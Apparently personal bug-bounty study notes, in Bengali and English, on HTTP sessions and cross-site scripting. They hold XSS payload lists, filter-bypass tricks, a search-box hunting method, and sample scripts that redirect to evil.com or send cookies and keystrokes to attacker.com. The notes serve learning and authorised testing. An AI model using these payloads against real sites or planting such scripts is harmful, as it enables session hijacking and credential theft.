            ১. রেস্টুরেন্টে প্রবেশ (Request): তুমি দোকানে ঢুকে ওয়েটারকে বললে, "ভাই, এক প্লেট কাচ্চি দেন।" ওয়েটার খাবার দিয়ে গেল। কিন্তু ওই দোকানে নিয়ম হলো—কাউকে তারা মনে রাখে না। তুমি ৫ মিনিট পর পানি চাইলে সে তোমাকে চিনবে না, আবার নাম-ঠিকানা জিজ্ঞেস করবে। এটা হলো Stateless অবস্থা (যেমন সাধারণ HTTP)।
            ২. টোকেন বা মেমো (Session ID): এই সমস্যা মেটাতে দোকানদার নতুন নিয়ম করল। তুমি ঢোকার সাথে সাথে তোমাকে একটা সিরিয়াল নম্বর বা টোকেন দেওয়া হলো (যেমন: নম্বর ১০৫)। এই টোকেনটা হলো তোমার Session ID।
            ৩. খাতা বা রেজিস্টার (Server-side Storage): কাউন্টারে থাকা বড় খাতায় ক্যাশিয়ার ১০৫ নম্বর সিরিয়ালের পাশে লিখে রাখল—সে কী কী অর্ডার করেছে, কয় গ্লাস পানি খেয়েছে এবং তার বিল কত হয়েছে। এই খাতাটা হলো Server-side Session।
            ৪. সুবিধা (Tracking): এখন তুমি যতবার ওয়েটারকে ডাকবে, শুধু তোমার হাতের ওই ১০৫ নম্বর টোকেনটা দেখাবে। ওয়েটার কাউন্টারে গিয়ে খাতা দেখে বুঝে যাবে—"ওহ, ইনি তো ১০৫ নম্বর, উনি অলরেডি কাচ্চি খেয়েছেন, এখন ওনাকে বোরহানি দিতে হবে।" তোমাকে বারবার নিজের পরিচয় দিতে হচ্ছে না।
            ৫. বিদায় (Session Expiry): খাওয়া শেষ করে বিল দিয়ে যখন তুমি টোকেনটা ফেরত দিয়ে দোকান থেকে বেরিয়ে যাবে, তখন ক্যাশিয়ার খাতা থেকে ১০৫ নম্বরের ডাটা মুছে ফেলবে। এটাই হলো Session End বা Logout। আর যদি তুমি টোকেন পকেটে নিয়ে চলে যাও কিন্তু অনেকক্ষণ আর দোকানে না ফেরো, দোকানদার ধরে নেবে তুমি চলে গেছ এবং সে লিস্ট থেকে তোমার নাম কেটে দেবে (যাকে বলে Session Timeout)।
            সংক্ষেপে:
            তুমি: ইউজার।
            টোকেন: সেশন আইডি (Session ID)।
            দোকানের খাতা: সার্ভার (যেখানে তথ্য জমা থাকে)।
            সুবিধা: বারবার পরিচয় না দিয়েও পুরো সময়টা নিরবচ্ছিন্নভাবে সেবা পাওয়া।
=====================================================
# DOM (Document Object Model): How browsers represent and update page content dynamically.
# What is cross-site scripting (XSS)?
--> XSS is a client-side code injection vulnerability where attacker-controlled JavaScript executes in a victim’s browser within the context of a trusted application.
--> Cross-Site Scripting (XSS) is a web security vulnerability that allows an attacker to inject malicious JavaScript into a web application, which then executes in the victim’s browser. It enables the attacker to bypass the Same Origin Policy and interact with the application as if they were the victim user. As a result, the attacker can perform any actions the user can perform and access the user’s data. If the victim has privileged access (such as an admin), the attacker may gain full control over the application’s functionality and data.
# How does XSS work? 
Cross-site scripting works by manipulating a vulnerable web site so that it returns malicious JavaScript to users. When the malicious code executes inside a victim's browser, the attacker can fully compromise their interaction with the application.
# XSS proof of concept
To confirm most XSS vulnerabilities, you can inject a simple JavaScript payload that makes the browser execute arbitrary code, commonly using alert() as a harmless proof of concept.
    # However, in Chrome (version 92 and later), cross-origin iframes are blocked from calling alert(), which affects some advanced XSS scenarios.
In such cases, the print() function can be used as an alternative PoC payload to demonstrate successful code execution.
#  Types of XSS attacks 
Reflected XSS, where the malicious script comes from the current HTTP request.
Stored XSS, where the malicious script comes from the website's database.
DOM-based XSS, where the vulnerability exists in client-side code rather than server-side code.
# Types of XSS attacks in Details
    # Reflected XSS: Reflected cross-site scripting (or XSS) arises when an application receives data in an HTTP request and includes that data within the immediate response in an unsafe way.
    https://insecure-website.com/search?term=gift
    https://insecure-website.com/search?term=<script>/*+Bad+stuff+here...+*/</script>
    
    # Impact of reflected XSS attacks
        --> Perform any action within the application that the user can perform.
        --> View any information that the user is able to view.
        --> Modify any information that the user is able to modify.
        --> Initiate interactions with other application users, including malicious attacks, that will appear to originate from the initial victim user.
    # Testing for reflected XSS vulnerabilities
        --> Test every entry point. [Examples: URL parameters, form fields, request body, file path, and sometimes HTTP headers.]

        --> Submit random alphanumeric values. [Send a random value (like A7x9B2QK)]

        --> Determine the reflection context. [Find where the value appears in the page.Normal text , Inside HTML tag, Inside attribute , Inside JavaScript code]

        --> Test a candidate payload. [Replace the random value with a simple XSS payload to see if JavaScript runs]

        --> Test alternative payloads. [If the payload doesn’t work, the website might be filtering input. So try different XSS payloads based on the context.]
        --> Test the attack in a browser. [Finally, open the URL in a real browser and check if JavaScript executes.]
    
    # Stored XSS
        Stored cross-site scripting (also known as second-order or persistent XSS) arises when an application receives data from an untrusted source and includes that data within its later HTTP responses in an unsafe way.

    #   Impact of Stored XSS attacks
        --> The attacker can carry out any of the actions that are applicable to the impact of reflected XSS vulnerabilities.
        --> In terms of exploitability, the key difference between reflected and stored XSS is that a stored XSS vulnerability enables attacks that are self-contained within the application itself.
        --> 
        --> 
        -->
        --> 

    #   Testing for Stored XSS vulnerabilities
        --> Parameters or other data within the URL query string and message body.
        --> The URL file path.
        HTTP request headers that might not be exploitable in relation to reflected XSS.
        --> Any out-of-band routes via which an attacker can deliver data into the application. The routes that exist depend entirely on the functionality implemented by the application: a webmail application will process data received in emails; an application displaying a Twitter feed might process data contained in third-party tweets; and a news aggregator will include data originating on other web sites.

        --> 
        -->
        --> 
# Cross-site scripting contexts
    XSS context means where and how user input appears in the web page response. Find the exact place in the response where attacker-controlled input appears. heck if the input is filtered, encoded, or modified by the application. Select payloads depending on context and test them. Some frameworks render input dynamically, unsafe input can trigger XSS.
# Reflection context:
    HTML Text context – <div>Your input: A7x9B2QK</div> 
    HTML Attribute context – <input value="A7x9B2QK">
    JavaScript string context – <script>var data='A7x9B2QK';</script>
    Template literal context – var msg=`Hello, A7x9B2QK`;
    Client-side template (AngularJS) – {{A7x9B2QK}}
    🔹 1. HTML Text Context [<script>alert(document.domain)</script>  ; 
<img src=1 onerror=alert(1)>]
    🔹 2. HTML Attribute Context [" autofocus onfocus=alert(document.domain) x="  ; <a href="javascript:alert(document.domain)"> ; <input value="" onfocus=alert(1) x="">]
    
# What Is an XSS Payload? [https://www.hackerone.com/knowledge-center/how-xss-payloads-work-code-examples-and-how-prevent-them]
XSS is a type of web security vulnerability that allows an attacker to inject malicious code into a website viewed by other users. XSS attacks are a serious threat to web security and can have significant consequences for both users and organizations.

The injected code (the payload) can be used to steal sensitive information from the users, such as their cookies or login credentials, or to perform actions on behalf of the user, such as posting comments or making purchases. XSS payloads can range from simple scripts that display a pop-up message to more complex attacks that steal sensitive information or take control of the user's browser.

There are two main types of XSS attacks: stored and reflected. In a stored XSS attack, the payload is permanently stored on the target website and executed every time a user views the affected page. In a reflected XSS attack, the payload is sent to the target website in a request and executed when the response is sent back to the user.
# List of Common XSS Payloads  
    Alert Box
        A simple payload that displays a pop-up message to the user. This can be used to test for XSS vulnerabilities or as a proof of concept for more advanced attacks.
        Code example: <script>alert("XSS")</script>
    Redirection
        A payload that redirects the user to another page, often a phishing site or a page controlled by the attacker.
        Code example: <script>window.location.href="https://evil.com"</script>
    Cookie Theft
        A payload that steals the user's cookie and sends it to an attacker's server. This can be used to hijack the user's session or steal sensitive information stored in the cookie.
        Note: All modern browsers implement security features to counter this.
        Code example:
        <script>new Image().src="https://attacker.com/cookie.php?cookie="+document.cookie</script>
    Keystroke Logging
        A payload that logs the user's keystrokes and sends them to an attacker's server. This can be used to steal sensitive information such as passwords or credit card numbers.
        Note: All modern browsers implement security features to counter this.
        Code example:
        <script>document.onkeypress = function(e) { new Image().src = "https://attacker.com/keylog.php?k=" + e.keyCode; }</script>
        Form Hijacking
        A payload that intercepts and changes form data before it is submitted. This can be used to steal sensitive information or to modify the contents of a web page.
        Code example:
        <script>document.forms[0].onsubmit = function() {document.forms[0].elements[0].value="hacked";}</script>
#
#
###### XSS payload কীভাবে চিন্তা করে তৈরি করতে হয় (attacker mindset) ######
    1️⃣ প্রথম প্রশ্ন: User input কোথায় যাচ্ছে?  
            এটা কি HTML body তে যাচ্ছে?
            এটা কি HTML attribute এ যাচ্ছে?
            এটা কি JavaScript এর ভিতরে যাচ্ছে?
            এটা কি URL parameter এ যাচ্ছে?
        <h1>Hello USER_INPUT</h1>
    2️⃣ দ্বিতীয় প্রশ্ন: Browser এটাকে কীভাবে interpret করবে?
            Browser তিনভাবে interpret করে:
                HTML
                JavaScript
                Attribute
        Payload context অনুযায়ী বদলাতে হয়।
            HTML context payload : <script>alert(1)</script>
            Attribute context payload : " onmouseover="alert(1)
            JS context payload : ";alert(1);//
    3️⃣ তৃতীয় প্রশ্ন: Filter আছে কি?
        অনেক সময় <script> block থাকে।
        তখন attacker ভাবে:
        script tag ছাড়া execute করা যায় কি?
        event handler ব্যবহার করা যায় কি?
        <img src=x onerror=alert(1)>
    4️⃣ চতুর্থ প্রশ্ন: Encoding bypass করা যায় কি?
        কখনো developer encoding ব্যবহার করে।
        তখন attacker ভাবে:
        URL encode
        HTML encode
        Unicode
    5️⃣ পঞ্চম প্রশ্ন: Payload execute হচ্ছে কি?
    Bug hunter সাধারণত প্রথমে simple test payload ব্যবহার করে।
        <script>alert(1)</script>
        <img src=x onerror=alert(1)>
    6️⃣ তারপর attacker ভাবে impact কী হতে পারে
        cookie access
        DOM change
        redirect
        account action
    7️⃣ Bug hunter mindset (সবচেয়ে গুরুত্বপূর্ণ)
    XSS খুঁজতে গেলে মাথায় সাধারণত এই প্রশ্নগুলো আসে:
        User input কোথায় reflect হচ্ছে?
        Context কি? (HTML / JS / attribute)
        Filter আছে কি?
        Filter bypass করা যাবে কি?
        Payload execute হচ্ছে কি?
        Impact বাড়ানো যাবে কি?

# Real-world XSS practical checklist (list) এখানে XSS পাওয়া যায়):
    Profile & Account Areas
        Profile name / display name
        User bio / about section
        Profile picture caption
        Account settings fields
    Content Posting Areas
        Blog comment
        Forum post
        Review / rating comment
        Support ticket message
        Product review text
    Search & Filter Features
        Search box
        Advanced search filters
        Sort / filter parameters
        Pagination parameters (page=)
    URL Related
        Redirect URL parameters (redirect=, next=)
        Error page parameters (error=, msg=)
        Success / notification messages
    Messaging Features
        Chat message
        Inbox message subject
        Notification text
    File Related
        File upload filename
        Image title / caption
        Attachment description
    Admin / Dashboard Areas
        Admin panel search
        Admin note fields
        Internal comment systems
    JavaScript / DOM Based
        innerHTML rendering
        document.write()
        JavaScript template rendering
        Dynamic DOM updates
    Hidden / Less Obvious Places
        Language selector parameter
        Theme selector
        Coupon code field
        Invite link message
        Share link preview
💡 বাস্তবে bug hunters প্রথমে সাধারণত এই ৫ জায়গা থেকেই শুরু করে (কারণ এখানে XSS বেশি পাওয়া যায়):
Search parameter
Comment / review section
Profile fields
Error / message parameters
Redirect parameters

# নিচে **advanced XSS testing locations (bug bounty hunters যেখানে প্রায়ই valid XSS পায়)** — শুধু **list** দেওয়া হলো।
### URL & Navigation Related
1. `redirect` parameter
2. `returnUrl` / `next` parameter
3. `callback` parameter
4. `continue` parameter
5. `destination` parameter
### Search & Filtering
6. Search query parameter (`q`, `query`, `search`)
7. Filter value parameter
8. Sort parameter
9. Pagination (`page`, `offset`)
10. Category filter
### User Generated Content
11. Username / display name
12. Nickname field
13. Profile bio
14. Status update
15. Public profile links
### Messaging & Interaction
16. Comment field
17. Reply field
18. Chat message
19. Forum post title
20. Support ticket description
### File & Media
21. File upload filename
22. Image title
23. Image alt text
24. Image caption
25. Document title
### Hidden or Less Obvious Inputs
26. Error message parameters
27. Notification text
28. Invite message text
29. Coupon / promo code field
30. Referral parameter

# Most use Payload 
    Universal quick test payloads :  
        <script>alert(1)</script>
        <img src=x onerror=alert(1)>
    DOM XSS Testing Payloads : 
        #<img src=x onerror=alert(1)>
        javascript:alert(1)
        "><svg/onload=alert(1)>
    Filter Bypass Payloads :
        <img src=x onerror=confirm(1)>
        <svg><script>alert(1)</script>
        <svg onload=confirm(1)>
        <img src=x onerror=confirm(1)>
        <video><source onerror=alert(1)>
        <math href="javascript:alert(1)">
    Details toggle payload : <details open ontoggle=alert(1)>
    Anchor javascript protocol : <a href=javascript:alert(1)>click</a>
    iframe payload : <iframe src=javascript:alert(1)>
    Body event payload : <body onload=alert(1)>
    Attribute breakout : " onmouseover="alert(1)
    Image with quote break : "><img src=x onerror=alert(1)>
    Input autofocus trick : <input autofocus onfocus=alert(1)>
    <svg/onload=alert(1)>
    Simple HTML tag event : <img src=x onerror=alert(1)> 
#
# Medthology 
    নিচে **Search Box → XSS Hunting Complete Methodology (Noob → Pro)** ধাপে ধাপে সাজানো হলো। এটি এমনভাবে করা হয়েছে যাতে তুমি **একটা সাধারণ search field থেকে শুরু করে advanced testing পর্যন্ত যেতে পারো**।
# Search Box XSS Hunting Methodology
## 1️⃣ Search box এ কিছু search করো
        যেকোনো text দাও।
        test123
## 2️⃣ Input page‑এ দেখায় কি না দেখো
    Search করার পরে লক্ষ্য করো:
    * Page‑এ কি লেখা আসে?
    * Example:
    Search results for: test123
👉 যদি input **page‑এ reflect হয়** → XSS possibility আছে।
# 3️⃣ URL check করো
        দেখো URL‑এ parameter এসেছে কি না।
        Example:
        site.com/search?q=test123
👉 Parameter থাকলে XSS test করা সহজ হয়।
# 4️⃣ Inspect Element খুলে দেখো
    Inspect Element এ দেখো input কোথায় বসেছে।
    Possible places:
### HTML body
<h1>Search results for test123</h1>
### HTML attribute : <input value="test123">
### JavaScript : var query="test123"
👉 এখানে **context বুঝা খুব গুরুত্বপূর্ণ**।
# 5️⃣ Page Source check করো
Right click → **View Page Source**
দেখো:
* input server side render হচ্ছে কি না
* raw HTML এ reflect করছে কি না
Example: Search results for test123
# 6️⃣ Special character test
এখন special character দাও।
< > ' " `
Example: test<
দেখো:
* encode করছে?
* নাকি raw দেখাচ্ছে?
Example encode: &lt;
👉 encode না করলে **XSS risk বেশি**।
# 7️⃣ HTML injection test
এখন একটা HTML tag দাও।
Example: <b>test</b>
দেখো:
* text দেখাচ্ছে?
* নাকি **bold হয়ে গেছে**
👉 যদি render হয় → **HTML injection possible**।
# 8️⃣ Script injection test
এখন simple script test করো।
<script>alert(1)</script>
দেখো:
* execute হচ্ছে?
* encode করছে?
# 9️⃣ Script block হলে tag test করো
অনেক সময় `<script>` block করে।

তখন অন্য tag দাও।
<img src=x>
দেখো:
* broken image দেখাচ্ছে?
👉 দেখালে HTML injection confirm।
# 🔟 Event handler test
এখন event handler test করো।
<img src=x onerror=alert(1)>
দেখো alert আসে কি না।
# 1️⃣1️⃣ Attribute breakout test
যদি input attribute এর ভিতরে থাকে।
Example: <input value="test">
Payload idea: " autofocus onfocus=alert(1)
দেখো attribute break হয় কি না।
# 1️⃣2️⃣ Tag break test

Example payload: "><img src=x onerror=alert(1)>
👉 এটা attribute থেকে বের হয়ে HTML inject করে।
# 1️⃣3️⃣ DOM XSS check
Inspect এ JavaScript দেখো।
এই keyword গুলো খুঁজো:
innerHTML
document.write
location.search
location.hash
Example:javascript
element.innerHTML = location.search
👉 এটা **DOM XSS indicator**।
# 1️⃣4️⃣ URL hash test
Test করো: site.com/page#test
দেখো page এ reflect হচ্ছে কি না।
# 1️⃣5️⃣ Filter check
দেখো filter কী block করছে।

Test:
<script>
<img
svg
onerror

# 1️⃣6️⃣ Encoding bypass test
Test করো:
* URL encoding
* HTML encoding

Example: %3Cscript%3E
# 1️⃣7️⃣ Different tag test
Common tags:
* img
* svg
* iframe
* details
* video
# 1️⃣8️⃣ Event handler test
Common events:
* onerror
* onload
* onmouseover
* onfocus
# 1️⃣9️⃣ DOM rendering test
JavaScript কি dynamically content বসাচ্ছে?
Example: javascript
innerHTML = userInput
# 2️⃣0️⃣ Impact test
শেষে impact test করো।

Example PoC:
```javascript
alert(document.domain)
# Real Bug Hunter Mental Questions
Search test করার সময় নিজেকে জিজ্ঞেস করো:
1. Input reflect হচ্ছে?
2. কোথায় reflect হচ্ছে?
3. Context কি?
4. Encode করছে?
5. Filter আছে?
6. HTML inject করা যায়?
7. Event trigger করা যায়?
8. DOM manipulation হচ্ছে?
# Pro Hunter Observation
Pro hunters সবসময় দেখে:
* HTML structure
* JavaScript logic
* encoding pattern
* filtering system

